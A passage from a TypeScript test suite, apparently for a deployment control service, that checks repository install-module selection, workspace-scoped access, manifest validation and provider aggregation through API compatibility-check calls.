        apiVersion: "takosumi.com/v2.1",
        kind: "Repository",
        install: {
          modules: {
            ".": { inputs: [] },
            "deploy/takoform": { inputs: [] },
          },
        },
      },
    },
  });

  const preview = await controlJson<{
    readonly repositoryInstallUx: {
      readonly status: "accepted";
      readonly installConfigId: string;
    };
  }>(
    {
      operations,
      store: accountStore,
      cookie,
      method: "POST",
      path: `/api/v1/sources/${seeded.source.id}/compatibility-check`,
      body: {
        sourceSnapshotId: seeded.snapshot.id,
        capsuleName: "repo-default",
        compileInstallUx: true,
      },
    },
    201,
  );

  expect(runner.capsuleSourceFileJobs).toHaveLength(1);
  expect(runner.capsuleSourceFileJobs[0]?.modulePath).toBe("deploy/takoform");
  const derivedInstallConfig = await operations.capsules.getInstallConfig(
    preview.repositoryInstallUx.installConfigId,
  );
  expect(derivedInstallConfig.modulePath).toBe("deploy/takoform");
  expect(derivedInstallConfig.sourceSelector).toEqual({
    url: seeded.source.url,
    path: seeded.source.defaultPath,
  });
  expect(derivedInstallConfig.store).toMatchObject({
    provider: "Repository",
    suggestedName: "repository-default",
    name: { ja: "リポジトリ名", en: "Repository name" },
    description: { ja: "リポジトリの説明", en: "Repository description" },
    source: { url: seeded.source.url },
  });
  expect(derivedInstallConfig.store?.provider).not.toBe("catalog");
  // Source-URL-matched InstallConfig rows are not policy/provider selectors;
  // repository compilation uses only the generic host config.
  expect(derivedInstallConfig.sourceBuild).toBeUndefined();
  expect(derivedInstallConfig.lifecycleActions).toBeUndefined();


  await deployStore.putSourceSnapshot({
    ...seeded.snapshot,
    repositoryModules: repositoryModules(["deploy/first", "deploy/second"]),
    repositoryManifest: {
      status: "present",
      digest,
      document: {
        apiVersion: "takosumi.com/v2",
        kind: "Repository",
        install: {
          modules: {
            "deploy/first": { inputs: [] },
            "deploy/second": { inputs: [] },
          },
        },
      },
    },
  });
  const selectionRequired = await controlJson<{
    readonly error: {
      readonly code: string;
      readonly details?: { readonly diagnosticCode?: string };
    };
  }>(
    {
      operations,
      store: accountStore,
      cookie,
      method: "POST",
      path: `/api/v1/sources/${seeded.source.id}/compatibility-check`,
      body: {
        sourceSnapshotId: seeded.snapshot.id,
        capsuleName: "repo-default",
        compileInstallUx: true,
      },
    },
    400,
  );
  expect(selectionRequired.error).toMatchObject({
    code: "repository_install_ux_invalid",
    details: {
      diagnosticCode: "repository_install_module_selection_required",
    },
  });
  expect(runner.capsuleSourceFileJobs).toHaveLength(1);

  await deployStore.putSourceSnapshot({
    ...seeded.snapshot,
    repositoryModules: repositoryModules(["."]),
    repositoryManifest: {
      status: "present",
      digest,
      document: {
        apiVersion: "takosumi.com/v2.1",
        kind: "Repository",
        install: {
          modules: {
            ".": { inputs: [] },
            "deploy/takoform": { inputs: [] },
          },
        },
      },
    },
  });
  await deployStore.putInstallConfig({
    ...seeded.installConfig,
    id: "icfg_repo_default_ambiguous",
    name: "repo-default-ambiguous",
  });
  const historicalSharedRowsIgnored = await controlJson<{
    readonly repositoryInstallUx: {
      readonly status: "accepted";
      readonly installConfigId: string;
    };
  }>(
    {
      operations,
      store: accountStore,
      cookie,
      method: "POST",
      path: `/api/v1/sources/${seeded.source.id}/compatibility-check`,
      body: {
        sourceSnapshotId: seeded.snapshot.id,
        capsuleName: "repo-default",
        compileInstallUx: true,
      },
    },
    201,
  );
  expect(historicalSharedRowsIgnored.repositoryInstallUx.status).toBe(
    "accepted",
  );
  expect(runner.capsuleSourceFileJobs).toHaveLength(2);

  const missing = await seedCapsuleModel(deployStore, {
    workspaceId: seeded.workspace.id,
    sourceId: "src_repo_default_missing",
    snapshotId: "snap_repo_default_missing",
    capsuleId: "cap_repo_default_missing",
    installConfigId: "icfg_repo_default_unlisted",
    name: "repo-default-missing",
    sourceUrl: "https://git.example.com/example/unlisted.git",
  });
  await deployStore.putSourceSnapshot({
    ...missing.snapshot,
    repositoryModules: repositoryModules(["deploy/only"]),
    repositoryManifest: {
      status: "present",
      digest,
      document: {
        apiVersion: "takosumi.com/v1",
        kind: "Repository",
        install: { modules: { "deploy/only": { inputs: [] } } },
      },
    },
  });
  const genericBase = await controlJson<{
    readonly repositoryInstallUx: {
      readonly status: "accepted";
      readonly installConfigId: string;
    };
  }>(
    {
      operations,
      store: accountStore,
      cookie,
      method: "POST",
      path: `/api/v1/sources/${missing.source.id}/compatibility-check`,
      body: {
        sourceSnapshotId: missing.snapshot.id,
        capsuleName: "repo-default-missing",
        compileInstallUx: true,
      },
    },
    201,
  );
  expect(genericBase.repositoryInstallUx.status).toBe("accepted");
  expect(runner.capsuleSourceFileJobs).toHaveLength(3);

  await controlJson(
    {
      operations,
      store: accountStore,
      cookie,
      method: "POST",
      path: `/api/v1/sources/${seeded.source.id}/compatibility-check`,
      body: {
        sourceSnapshotId: seeded.snapshot.id,
        modulePath: "deploy/manual",
        installConfigId: seeded.installConfig.id,
      },
    },
    201,
  );
  expect(runner.capsuleSourceFileJobs[3]?.modulePath).toBe("deploy/manual");

});

test("the repository module index owns module choice over historical Store profile rows", async () => {
  const accountStore = new InMemoryAccountsStore();
  const cookie = seedSession(accountStore);
  const deployStore = new InMemoryOpenTofuControlStore();
  const runner = recordingRunner();
  const repositoryUrl = "https://git.example.com/example/profiled-app.git";
  const profile = (input: {
    readonly id: string;
    readonly key: string;
    readonly modulePath: string;
    readonly recommended: boolean;
    readonly order: number;
  }): InstallConfig => ({
    id: input.id,
    name: input.key,
    sourceSelector: { url: repositoryUrl, path: "." },
    modulePath: input.modulePath,
    variableMapping: { selected_profile: input.key },
    outputAllowlist: {},
    policy: { quota: { profile_fixture: input.order } },
    store: {
      source: { url: repositoryUrl, path: "." },
      order: 1,
      surface: "service",
      kind: "application",
      provider: "must-not-select-profile",
      suggestedName: "profiled-app",
      badge: { ja: "追加", en: "Install" },
      name: { ja: "Profiled app", en: "Profiled app" },
      description: { ja: "Profiled app", en: "Profiled app" },
      deploymentProfile: {
        key: input.key,
        label: { ja: input.key, en: input.key },
        description: { ja: `${input.key} 説明`, en: `${input.key} detail` },
        order: input.order,
        recommended: input.recommended,
      },
    },
    createdAt: "2026-08-16T00:00:00.000Z",
    updatedAt: "2026-08-16T00:00:00.000Z",
  });
  const managed = profile({
    id: "icfg_profile_managed",
    key: "managed-v1",
    modulePath: "deploy/managed",
    recommended: true,
    order: 20,
  });
  const byoc = profile({
    id: "icfg_profile_byoc",
    key: "byoc-v1",
    modulePath: "deploy/byoc",
    recommended: false,
    order: 10,
  });
  const missing = profile({
    id: "icfg_profile_missing",
    key: "missing-module-v1",
    modulePath: "deploy/missing",
    recommended: false,
    order: 30,
  });
  const { operations } = await createTakosumiService({
    authorizeInterfaceBearer: () => undefined,
    role: "takosumi-api",
    runtimeEnv: { TAKOSUMI_DEV_MODE: "1" },
    opentofuControlStore: deployStore,
    opentofuRunner: runner,
    artifactReferenceAllocator: new ObjectKeyArtifactReferenceAllocator(),
    operatorInstallConfigs: [managed, byoc, missing],
  });
  const seeded = await seedCapsuleModel(deployStore, {
    workspaceId: "ws_profile_preflight",
    sourceId: "src_profile_preflight",
    snapshotId: "snap_profile_preflight",
    capsuleId: "cap_profile_seed",
    installConfigId: "icfg_profile_seed",
    sourceUrl: repositoryUrl,
  });
  await deployStore.putSourceSnapshot({
    ...seeded.snapshot,
    repositoryModules: repositoryModules(["deploy/managed", "deploy/byoc"]),
    repositoryManifest: {
      status: "present",
      digest: `sha256:${"9".repeat(64)}`,
      document: {
        apiVersion: "takosumi.com/v2.1",
        kind: "Repository",
        install: {
          modules: {
            "deploy/managed": { inputs: [] },
            "deploy/byoc": { inputs: [] },
          },
        },
      },
    },
  });

  await controlJson(
    {
      operations,
      store: accountStore,
      cookie,
      method: "GET",
      path: `/api/v1/sources/${seeded.source.id}/snapshots/${seeded.snapshot.id}/deployment-profiles`,
    },
    404,
  );
  expect(runner.capsuleSourceFileJobs).toHaveLength(0);

  await controlJson(
    {
      operations,
      store: accountStore,
      cookie,
      method: "POST",
      path: `/api/v1/sources/${seeded.source.id}/compatibility-check`,
      body: {
      sourceSnapshotId: seeded.snapshot.id,
      capsuleName: "profiled-app",
      compileInstallUx: true,
        deploymentProfileKey: "retired-profile",
      },
    },
    400,
  );
  expect(runner.capsuleSourceFileJobs).toHaveLength(0);

  const accepted = await controlJson<{
    readonly repositoryInstallUx: {
      readonly status: "accepted";
      readonly installConfigId: string;
    };
  }>(
    {
      operations,
      store: accountStore,
      cookie,
      method: "POST",
      path: `/api/v1/sources/${seeded.source.id}/compatibility-check`,
      body: {
        sourceSnapshotId: seeded.snapshot.id,
        capsuleName: "profiled-app",
        compileInstallUx: true,
        modulePath: "deploy/managed",
      },
    },
    201,
  );
  expect(runner.capsuleSourceFileJobs).toHaveLength(1);
  expect(runner.capsuleSourceFileJobs[0]?.modulePath).toBe("deploy/managed");
  const derived = await operations.capsules.getInstallConfig(
    accepted.repositoryInstallUx.installConfigId,
  );
  expect(derived.modulePath).toBe("deploy/managed");
  expect(derived.variableMapping).toEqual({});
  expect(derived.policy).not.toEqual(byoc.policy);
  expect(derived.store).toBeUndefined();

  const explicitProfileMatch = await controlJson<{
    readonly repositoryInstallUx: {
      readonly status: "accepted";
      readonly installConfigId: string;
    };
  }>(
    {
      operations,
      store: accountStore,
      cookie,
      method: "POST",
      path: `/api/v1/sources/${seeded.source.id}/compatibility-check`,
      body: {
        sourceSnapshotId: seeded.snapshot.id,
        capsuleName: "profiled-app",
        compileInstallUx: true,
        modulePath: "deploy/byoc",
      },
    },
    201,
  );
  // The explicit indexed module is a distinct compile selection; historical
  // profile rows are not consulted.
  expect(runner.capsuleSourceFileJobs).toHaveLength(2);
  expect(runner.capsuleSourceFileJobs[1]?.modulePath).toBe("deploy/byoc");
  const explicitlyMatched = await operations.capsules.getInstallConfig(
    explicitProfileMatch.repositoryInstallUx.installConfigId,
  );
  expect(explicitlyMatched.modulePath).toBe("deploy/byoc");

  const profileDoesNotOverrideManifest = await controlJson<{
    readonly repositoryInstallUx: {
      readonly status: "accepted";
      readonly installConfigId: string;
    };
  }>(
    {
      operations,
      store: accountStore,
      cookie,
      method: "POST",
      path: `/api/v1/sources/${seeded.source.id}/compatibility-check`,
      body: {
        sourceSnapshotId: seeded.snapshot.id,
        capsuleName: "profiled-app",
        compileInstallUx: true,
        modulePath: "deploy/managed",
      },
    },
    201,
  );
  expect(profileDoesNotOverrideManifest.repositoryInstallUx.status).toBe(
    "accepted",
  );
  // Repeating the indexed module converges on the same deterministic
  // preview identity; no profile row can create a third policy variant.
  expect(runner.capsuleSourceFileJobs).toHaveLength(2);
});

test("historical profile rows cannot override an explicit indexed module path", async () => {
  const accountStore = new InMemoryAccountsStore();
  const cookie = seedSession(accountStore);
  const deployStore = new InMemoryOpenTofuControlStore();
  const runner = recordingRunner();
  const repositoryUrl = "https://git.example.com/example/profiled-app-path-authority.git";
  const managed: InstallConfig = {
    id: "icfg_profile_path_managed",
    name: "managed-v1",
    sourceSelector: { url: repositoryUrl, path: "." },
    modulePath: "deploy/managed",
    variableMapping: { selected_profile: "managed-v1" },
    outputAllowlist: {},
    policy: {},
    store: {
      source: { url: repositoryUrl, path: "." },
      order: 1,
      surface: "service",
      kind: "application",
      provider: "generic",
      suggestedName: "profiled-app",
      badge: { ja: "追加", en: "Install" },
      name: { ja: "Profiled app", en: "Profiled app" },
      description: { ja: "Profiled app", en: "Profiled app" },
      deploymentProfile: {
        key: "managed-v1",
        label: { ja: "managed", en: "managed" },
        description: { ja: "managed", en: "managed" },
        order: 1,
        recommended: true,
      },
    },
    createdAt: "2026-08-16T00:00:00.000Z",
    updatedAt: "2026-08-16T00:00:00.000Z",
  };
  const { operations } = await createTakosumiService({
    authorizeInterfaceBearer: () => undefined,
    role: "takosumi-api",
    runtimeEnv: { TAKOSUMI_DEV_MODE: "1" },
    opentofuControlStore: deployStore,
    opentofuRunner: runner,
    artifactReferenceAllocator: new ObjectKeyArtifactReferenceAllocator(),
    operatorInstallConfigs: [managed],
  });
  const seeded = await seedCapsuleModel(deployStore, {
    workspaceId: "ws_profile_path_authority",
    sourceId: "src_profile_path_authority",
    snapshotId: "snap_profile_path_authority",
    sourceUrl: repositoryUrl,
  });
  await deployStore.putSourceSnapshot({
    ...seeded.snapshot,
    repositoryModules: repositoryModules([".", "deploy/managed"]),
    repositoryManifest: {
      status: "present",
      digest: `sha256:${"8".repeat(64)}`,
      document: {
        apiVersion: "takosumi.com/v2.1",
        kind: "Repository",
        install: {
          modules: {
            ".": { inputs: [] },
            "deploy/managed": { inputs: [] },
          },
        },
      },
    },
  });
  const response = await controlJson<{
    readonly repositoryInstallUx: {
      readonly status: "accepted";
      readonly installConfigId: string;
    };
  }>(
    {
      operations,
      store: accountStore,
      cookie,
      method: "POST",
      path: `/api/v1/sources/${seeded.source.id}/compatibility-check`,
      body: {
        sourceSnapshotId: seeded.snapshot.id,
        capsuleName: "profiled-app",
        compileInstallUx: true,
        modulePath: ".",
      },
    },
    201,
  );
  expect(
    (await operations.capsules.getInstallConfig(
      response.repositoryInstallUx.installConfigId,
    )).modulePath,
  ).toBe(".");
});

test("SourceSnapshot install module projection is bounded, ordered, and Workspace-scoped", async () => {
  const accountStore = new InMemoryAccountsStore();
  const cookie = seedSession(accountStore);
  const foreignCookie = seedSession(accountStore, "foreign_install_modules");
  const deployStore = new InMemoryOpenTofuControlStore();
  const { operations } = await createTakosumiService({
    authorizeInterfaceBearer: () => undefined,
    role: "takosumi-api",
    runtimeEnv: { TAKOSUMI_DEV_MODE: "1" },
    opentofuControlStore: deployStore,
    opentofuRunner: recordingRunner(),
    artifactReferenceAllocator: new ObjectKeyArtifactReferenceAllocator(),
  });
  const seeded = await seedCapsuleModel(deployStore, {
    workspaceId: "ws_install_modules_projection",
    sourceId: "src_install_modules_projection",
    snapshotId: "snap_install_modules_projection",
  });
  const manifestDigest = `sha256:${"a".repeat(64)}`;
  await deployStore.putSourceSnapshot({
    ...seeded.snapshot,
    repositoryModules: repositoryModules([".", "deploy/takoform"]),
    repositoryManifest: {
      status: "present",
      digest: manifestDigest,
      document: {
        apiVersion: "takosumi.com/v2.1",
        kind: "Repository",
        install: {
          // Deliberately insert non-root first: the public projection has a
          // deterministic path order independent of repository JSON order.
          modules: {
            "deploy/takoform": { inputs: [] },
            ".": { inputs: [] },
          },
        },
      },
    },
  });

  const listed = await controlJson<{
    readonly status: "ready";
    readonly sourceSnapshotId: string;
    readonly scopePath: string;
    readonly modules: readonly {
      readonly path: string;
      readonly providerPackages: readonly unknown[];
      readonly rootProviderRequirements: readonly unknown[];
    }[];
  }>(
    {
      operations,
      store: accountStore,
      cookie,
      method: "GET",
      path: `/api/v1/sources/${seeded.source.id}/snapshots/${seeded.snapshot.id}/install-modules`,
    },
    200,
  );
  expect(listed).toEqual({
    status: "ready",
    sourceSnapshotId: seeded.snapshot.id,
    scopePath: ".",
    modules: [
      { path: ".", providerPackages: [], rootProviderRequirements: [] },
      {
        path: "deploy/takoform",
        providerPackages: [],
        rootProviderRequirements: [],
      },
    ],
  });
  expect(JSON.stringify(listed)).not.toMatch(/document|inputs|policy/u);

  await deployStore.putSourceSnapshot({
    ...seeded.snapshot,
    repositoryModules: repositoryModules([]),
    repositoryManifest: {
      status: "present",
      digest: manifestDigest,
      document: {
        apiVersion: "takosumi.com/v2.1",
        kind: "Repository",
        install: {
          modules: {
            // The parser accepts a canonical key syntactically, but the
            // public module projection must never turn an individual file
            // into an install-module directory choice.
            "deploy/main.tf": { inputs: [] },
          },
        },
      },
    },
  });
  const fileChoice = await controlJson<{
    readonly status: "ready";
    readonly sourceSnapshotId: string;
    readonly scopePath: string;
    readonly modules: readonly [];
  }>(
    {
      operations,
      store: accountStore,
      cookie,
      method: "GET",
      path: `/api/v1/sources/${seeded.source.id}/snapshots/${seeded.snapshot.id}/install-modules`,
    },
    200,
  );
  expect(fileChoice).toEqual({
    status: "ready",
    sourceSnapshotId: seeded.snapshot.id,
    scopePath: ".",
    modules: [],
  });

  const foreign = await controlJson(
    {
      operations,
      store: accountStore,
      cookie: foreignCookie,
      method: "GET",
      path: `/api/v1/sources/${seeded.source.id}/snapshots/${seeded.snapshot.id}/install-modules`,
    },
    403,
  );
  expect(foreign).toHaveProperty("error");

  const unrelated = await seedCapsuleModel(deployStore, {
    workspaceId: "ws_install_modules_other",
    sourceId: "src_install_modules_other",
    snapshotId: "snap_install_modules_other",
    installConfigId: "cfg_install_modules_other",
    capsuleId: "cap_install_modules_other",
  });
  await controlJson(
    {
      operations,
      store: accountStore,
      cookie,
      method: "GET",
      path: `/api/v1/sources/${seeded.source.id}/snapshots/${unrelated.snapshot.id}/install-modules`,
    },
    404,
  );

  await deployStore.putSourceSnapshot({
    ...unrelated.snapshot,
    repositoryManifest: {
      status: "invalid",
      reason: "invalid_document",
      digest: `sha256:${"b".repeat(64)}`,
      diagnostic: "must not leave the server",
    },
  });
  const invalid = await controlJson<{
    readonly status: "invalid";
    readonly sourceSnapshotId: string;
    readonly scopePath: string;
    readonly reason: string;
    readonly modules: readonly [];
  }>(
    {
      operations,
      store: accountStore,
      cookie,
      method: "GET",
      path: `/api/v1/sources/${unrelated.source.id}/snapshots/${unrelated.snapshot.id}/install-modules`,
    },
    200,
  );
  expect(invalid).toEqual({
    status: "invalid",
    sourceSnapshotId: unrelated.snapshot.id,
    scopePath: ".",
    reason: "scan_unavailable",
    modules: [],
  });

  const absent = await seedCapsuleModel(deployStore, {
    workspaceId: "ws_install_modules_absent",
    sourceId: "src_install_modules_absent",
    snapshotId: "snap_install_modules_absent",
    installConfigId: "cfg_install_modules_absent",
    capsuleId: "cap_install_modules_absent",
  });
  const absentProjection = await controlJson<{
    readonly status: "invalid";
    readonly sourceSnapshotId: string;
    readonly scopePath: string;
    readonly reason: string;
    readonly modules: readonly [];
  }>(
    {
      operations,
      store: accountStore,
      cookie,
      method: "GET",
      path: `/api/v1/sources/${absent.source.id}/snapshots/${absent.snapshot.id}/install-modules`,
    },
    200,
  );
  expect(absentProjection).toEqual({
    status: "invalid",
    sourceSnapshotId: absent.snapshot.id,
    scopePath: ".",
    reason: "scan_unavailable",
    modules: [],
  });
});

test("repository compilation accepts exact indexed module authority while manifest assistance remains optional", async () => {
  const accountStore = new InMemoryAccountsStore();
  const cookie = seedSession(accountStore);
  const deployStore = new InMemoryOpenTofuControlStore();
  const runner = recordingRunner();
  const { operations } = await createTakosumiService({
    authorizeInterfaceBearer: () => undefined,
    role: "takosumi-api",
    runtimeEnv: { TAKOSUMI_DEV_MODE: "1" },
    opentofuControlStore: deployStore,
    opentofuRunner: runner,
    artifactReferenceAllocator: new ObjectKeyArtifactReferenceAllocator(),
  });
  const seeded = await seedCapsuleModel(deployStore, {
    workspaceId: "ws_plain_git_compile",
    sourceId: "src_plain_git_compile",
    snapshotId: "snap_plain_git_compile",
    capsuleId: "cap_plain_git_compile",
    installConfigId: "icfg_plain_git_compile",
    sourceUrl: "https://git.example.com/example/plain-opentofu.git",
  });

  const digest = `sha256:${"a".repeat(64)}`;
  await deployStore.putSourceSnapshot({
    ...seeded.snapshot,
    repositoryModules: repositoryModules([".", "deploy/manual"]),
    repositoryManifest: {
      status: "present",
      digest,
      document: {
        apiVersion: "takosumi.com/v2.1",
        kind: "Repository",
        install: {
          modules: {
            ".": { inputs: [] },
            "deploy/manual": { inputs: [] },
          },
        },
      },
    },
  });

  const selected = await controlJson<{
    readonly report: { readonly level: string };
    readonly repositoryInstallUx: {
      readonly status: "accepted";
      readonly installConfigId: string;
    };
  }>(
    {
      operations,
      store: accountStore,
      cookie,
      method: "POST",
      path: `/api/v1/sources/${seeded.source.id}/compatibility-check`,
      body: {
        sourceSnapshotId: seeded.snapshot.id,
        modulePath: "deploy/manual",
        capsuleName: "plain-git",
        compileInstallUx: true,
      },
    },
    201,
  );
  expect(selected.report.level).toBe("ready");
  expect(selected.repositoryInstallUx.status).toBe("accepted");
  expect(runner.capsuleSourceFileJobs).toHaveLength(1);
  expect(runner.capsuleSourceFileJobs[0]?.modulePath).toBe("deploy/manual");
  const selectedConfig = await operations.capsules.getInstallConfig(
    selected.repositoryInstallUx.installConfigId,
  );
  expect(selectedConfig.modulePath).toBe("deploy/manual");

  const undeclared = await controlJson<{
    readonly error: {
      readonly code: string;
      readonly details?: { readonly diagnosticCode?: string };
    };
  }>(
    {
      operations,
      store: accountStore,
      cookie,
      method: "POST",
      path: `/api/v1/sources/${seeded.source.id}/compatibility-check`,
      body: {
        sourceSnapshotId: seeded.snapshot.id,
        modulePath: "deploy/undeclared",
        capsuleName: "plain-git",
        compileInstallUx: true,
      },
    },
    400,
  );
  expect(undeclared.error).toMatchObject({
    code: "repository_install_ux_invalid",
    details: { diagnosticCode: "repository_install_ux_module_missing" },
  });
  expect(runner.capsuleSourceFileJobs).toHaveLength(1);

  const nonCanonicalAlias = await controlJson<{
    readonly error: {
      readonly code: string;
      readonly details?: { readonly diagnosticCode?: string };
    };
  }>(
    {
      operations,
      store: accountStore,
      cookie,
      method: "POST",
      path: `/api/v1/sources/${seeded.source.id}/compatibility-check`,
      body: {
        sourceSnapshotId: seeded.snapshot.id,
        modulePath: "./deploy/manual",
        capsuleName: "plain-git",
        compileInstallUx: true,
      },
    },
    400,
  );
  expect(nonCanonicalAlias.error).toMatchObject({
    code: "invalid_request",
    details: { diagnosticCode: "repository_install_ux_module_path_invalid" },
  });
  expect(runner.capsuleSourceFileJobs).toHaveLength(1);

  await deployStore.putSourceSnapshot({
    ...seeded.snapshot,
    repositoryModules: repositoryModules([".", "deploy/takoform", "deploy/manual"]),
    repositoryManifest: { status: "absent" },
  });
  const explicitWithoutManifest = await controlJson<{
    readonly report: { readonly level: string };
    readonly repositoryInstallUx: { readonly status: "absent" };
  }>(
    {
      operations,
      store: accountStore,
      cookie,
      method: "POST",
      path: `/api/v1/sources/${seeded.source.id}/compatibility-check`,
      body: {
        sourceSnapshotId: seeded.snapshot.id,
        modulePath: "deploy/manual",
        capsuleName: "plain-git",
        compileInstallUx: true,
      },
    },
    201,
  );
  expect(explicitWithoutManifest.report.level).toBe("ready");
  expect(explicitWithoutManifest.repositoryInstallUx).toEqual({ status: "absent" });
  expect(runner.capsuleSourceFileJobs).toHaveLength(1);
  expect(runner.capsuleSourceFileJobs[0]?.modulePath).toBe("deploy/manual");

  await deployStore.putSourceSnapshot({
    ...seeded.snapshot,
    repositoryModules: repositoryModules(["deploy/manual"]),
    repositoryManifest: { status: "absent" },
  });
  expect(runner.capsuleSourceFileJobs).toHaveLength(1);

  const result = await controlJson<{
    readonly report: { readonly level: string };
    readonly repositoryInstallUx: { readonly status: "absent" };
  }>(
    {
      operations,
      store: accountStore,
      cookie,
      method: "POST",
      path: `/api/v1/sources/${seeded.source.id}/compatibility-check`,
      body: {
        sourceSnapshotId: seeded.snapshot.id,
        capsuleName: "plain-git",
        compileInstallUx: true,
      },
    },
    201,
  );
  expect(result.report.level).toBe("ready");
  expect(result.repositoryInstallUx).toEqual({ status: "absent" });
  expect(runner.capsuleSourceFileJobs).toHaveLength(1);
  expect(runner.capsuleSourceFileJobs[0]?.modulePath).toBe("deploy/manual");

  await deployStore.putSourceSnapshot({
    ...seeded.snapshot,
    repositoryModules: repositoryModules(["deploy/manual", "deploy/manual-legacy"]),
    repositoryManifest: { status: "absent" },
  });

  await controlJson(
    {
      operations,
      store: accountStore,
      cookie,
      method: "POST",
      path: `/api/v1/sources/${seeded.source.id}/compatibility-check`,
      body: {
        sourceSnapshotId: seeded.snapshot.id,
        installConfigId: DEFAULT_CAPSULE_INSTALL_CONFIG_ID,
        modulePath: "deploy/manual-legacy",
      },
    },
    201,
  );
  expect(runner.capsuleSourceFileJobs).toHaveLength(2);
  expect(runner.capsuleSourceFileJobs[1]?.modulePath).toBe("deploy/manual-legacy");
});

test("repository compilation retains every required provider across selected-module files", async () => {
  const accountStore = new InMemoryAccountsStore();
  const cookie = seedSession(accountStore);
  const deployStore = new InMemoryOpenTofuControlStore();
  const baseRunner = recordingRunner();
  const runner: RecordingRunner = {
    ...baseRunner,
    readCapsuleSourceFiles: (job) => {
      baseRunner.capsuleSourceFileJobs.push(job);
      return Promise.resolve([
        {
          path: "main.tf",
          text: `
terraform {
  required_providers {
    cloudflare = { source = "cloudflare/cloudflare" }
  }
}

resource "cloudflare_workers_script" "app" {
  account_id  = "fixture-account"
  script_name = "fixture-app"
  content     = "export default { fetch() { return new Response('ok') } }"
}

output "launch_url" { value = "https://hello.takosumi.test" }
`,
        },
        {
          path: "providers.tf",
          text: `
terraform {
  required_providers {
    random = { source = "hashicorp/random" }
  }
}
`,
        },
      ]);
    },
  };
  const { operations } = await createTakosumiService({
    authorizeInterfaceBearer: () => undefined,
    role: "takosumi-api",
    runtimeEnv: { TAKOSUMI_DEV_MODE: "1" },
    opentofuControlStore: deployStore,
    opentofuRunner: runner,
    artifactReferenceAllocator: new ObjectKeyArtifactReferenceAllocator(),
  });
  const seeded = await seedCapsuleModel(deployStore, {
    workspaceId: "ws_multi_provider_module",
    sourceId: "src_multi_provider_module",
    snapshotId: "snap_multi_provider_module",
    capsuleId: "cap_multi_provider_module",
    installConfigId: "icfg_multi_provider_module",
    sourceUrl: "https://git.example.com/example/multi-provider.git",
  });
  await deployStore.putSourceSnapshot({
    ...seeded.snapshot,
    repositoryModules: repositoryModules(["deploy/selected"]),
    repositoryManifest: {
      status: "present",
      digest: `sha256:${"b".repeat(64)}`,
      document: {
        apiVersion: "takosumi.com/v2.1",
        kind: "Repository",
        install: {
          modules: { "deploy/selected": { inputs: [] } },
        },
      },
    },
  });

  const result = await controlJson<{
    readonly report: {
      readonly level: string;
      readonly providerPackages: readonly { readonly source: string }[];
      readonly rootProviderRequirements: readonly {
        readonly source: string;
        readonly moduleLocalName: string;
      }[];
    };
    readonly repositoryInstallUx: { readonly status: "accepted" };
  }>(
    {
      operations,
      store: accountStore,
      cookie,
      method: "POST",
      path: `/api/v1/sources/${seeded.source.id}/compatibility-check`,
      body: {
        sourceSnapshotId: seeded.snapshot.id,
        modulePath: "deploy/selected",
        capsuleName: "multi-provider",
        compileInstallUx: true,
      },
    },
    201,
  );

  expect(result.report.level).toBe("ready");
  expect(result.repositoryInstallUx.status).toBe("accepted");
  expect(
    result.report.providerPackages.map((provider) => provider.source),
  ).toEqual([
    "registry.opentofu.org/cloudflare/cloudflare",
    "registry.opentofu.org/hashicorp/random",
  ]);
  expect(runner.capsuleSourceFileJobs).toHaveLength(1);
  expect(runner.capsuleSourceFileJobs[0]?.modulePath).toBe("deploy/selected");
});

test("initial Plan and Apply keep the persisted repository sourceBuild after metadata changes", async () => {
  const accountStore = new InMemoryAccountsStore();
  const cookie = seedSession(accountStore);
  const deployStore = new InMemoryOpenTofuControlStore();
  const runner = recordingRunner();
  const { operations } = await createTakosumiService({
    authorizeInterfaceBearer: () => undefined,
    role: "takosumi-api",
    runtimeEnv: { TAKOSUMI_DEV_MODE: "1" },
    opentofuControlStore: deployStore,
    opentofuRunner: runner,
    executionEvidenceAuthority: FIXTURE_EXECUTION_EVIDENCE_AUTHORITY,
    artifactReferenceAllocator: new ObjectKeyArtifactReferenceAllocator(),
  });
  const seeded = await seedCapsuleModel(deployStore, {
    workspaceId: "ws_repo_source_build_pin",
    capsuleId: "cap_repo_source_build_seed",
    installConfigId: "icfg_repo_source_build_base",
    sourceUrl: "https://git.example.com/example/source-build.git",
  });
  const reviewedSourceId = `src_source_build_pin_${crypto.randomUUID().replaceAll("-", "")}`;
  const reviewedSnapshotId = `snap_source_build_pin_${crypto.randomUUID().replaceAll("-", "")}`;
  const reviewedSource = { ...seeded.source };
  delete reviewedSource.ownerCapsuleId;
  delete reviewedSource.createdByInstallPlanId;
  await deployStore.putSource({
    ...reviewedSource,
    id: reviewedSourceId,
    name: "source-build-pin-reviewed-source",
  });
  await deployStore.putSourceSnapshot({
    ...seeded.snapshot,
    id: reviewedSnapshotId,
    sourceId: reviewedSourceId,
    archiveRef: seeded.snapshot.archiveRef.replace(
      seeded.source.id,
      reviewedSourceId,
    ),
  });
  const digest = `sha256:${"e".repeat(64)}`;
  const reviewedSourceBuild: SourceBuildConfig = {
    commands: [
      { argv: ["bun", "run", "build", "--reviewed"] },
    ],
    outputs: ["dist/reviewed.js"],
  };
  const changedSourceBuild: SourceBuildConfig = {
    commands: [{ argv: ["bun", "run", "build", "--changed"] }],
    outputs: ["dist/changed.js"],
  };
  const manifestWithSourceBuild = (sourceBuild: SourceBuildConfig) => ({
    status: "present" as const,
    digest,
    document: {
      apiVersion: "takosumi.com/v2.3" as const,
      kind: "Repository" as const,
      install: {
        modules: {
          ".": {
            inputs: [],
            sourceBuild,
          },
        },
      },
    },
  });
  await deployStore.putSourceSnapshot({
    ...seeded.snapshot,
    id: reviewedSnapshotId,
    sourceId: reviewedSourceId,
    repositoryModules: repositoryModules(["."]),
    repositoryManifest: manifestWithSourceBuild(reviewedSourceBuild),
  });

  const preview = await controlJson<{
    readonly repositoryInstallUx: {
      readonly status: "accepted";
      readonly installConfigId: string;
    };
  }>(
    {
      operations,
      store: accountStore,
      cookie,
      method: "POST",
      path: `/api/v1/sources/${reviewedSourceId}/compatibility-check`,
      body: {
        sourceSnapshotId: reviewedSnapshotId,
        capsuleName: "source-build-pin",
        compileInstallUx: true,
      },
    },
    201,
  );
  const reviewedConfig = await operations.capsules.getInstallConfig(
    preview.repositoryInstallUx.installConfigId,
  );
  expect(reviewedConfig.sourceBuild).toEqual(reviewedSourceBuild);
  const created = await createInitialAuthorityFixture({
    operations,
    workspaceId: seeded.workspace.id,
    sourceId: reviewedSourceId,
    installConfig: reviewedConfig,
    name: "source-build-pin",
  });
  const capsuleConfig = await operations.capsules.getInstallConfig(
    created.installConfigId,
  );
